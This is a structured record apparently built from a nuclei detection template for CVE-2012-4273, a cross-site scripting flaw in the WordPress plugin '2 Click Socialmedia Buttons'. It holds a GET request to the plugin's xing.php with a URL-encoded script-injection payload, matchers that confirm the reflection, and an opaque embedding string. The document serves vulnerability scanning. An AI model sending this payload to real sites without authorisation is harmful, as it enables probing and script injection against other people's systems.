# Slot: cde5dc059c92fba5
## Domain
security/nuclei/medium

## Invariant
2 Click Socialmedia Buttons < 0.34 - Cross-Site Scripting

## Context
tags: cve, cve2012, wordpress, xss, wp-plugin, packetstorm, ppfeufer, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2012/CVE-2012-4273.yaml

## Actions
- mimic:http_request method=GET paths=[]
- mimic:http_request method=GET paths=['{{BaseURL}}/wp-content/plugins/2-click-socialmedia-buttons/libs/xing.php?xing-url=%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E']

## Gate
- word part=body values=['2 Click Social Media Buttons', 'Tags:'] cond=and
- word part=body values=['</script><script>alert(document.domain)</script>'] cond=or
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
8er47xb6/wPxAwsICgkE/gMEBAAD/Qvp8v3+5vvUCO///hMJ//j7FAgN9wD39goCBgAU8v0IA/4bDO0C+QLSHgkb9wLzBv0SBg4IDv71+/r4CAX/AwIBGBnx9uoj9uz+EPfwf+8BBPQV/OzrAAf5/BvqBvv0Ag4HA/IcAAkKBhcIFvoK/xcH/f4IEff9A//w+SHyE/ntACDxAe4QDgMBAwf7+Cn/1AkK//Xy+fvv9P38EBEJBPz0Ffv/+fcPEv7s9AIMDPv5Cu0lAvUA3gID8Av39P4N++4A+hsZEekN8ZvyCAns7wD4Bg0kEfveAgQX6Pr//fj56gsCKRID8gwJCdIIBwEN9grwBwfgBPv88gb3DP/6CwT49f/w9wTz/ecFBg/vHgfsKgcLAQHwAPsJDQYKAwEF9fUYBfby3+0I/KX6CA7w/A7Z5wf2E/cBAREK+QUE//c3EQX98RQFBen2C/sE+QH/EP3oCvT8++oM/AsHBwX6BAgbAe8BBAD3DhL2

## Metadata
- source: marked
- severity: medium
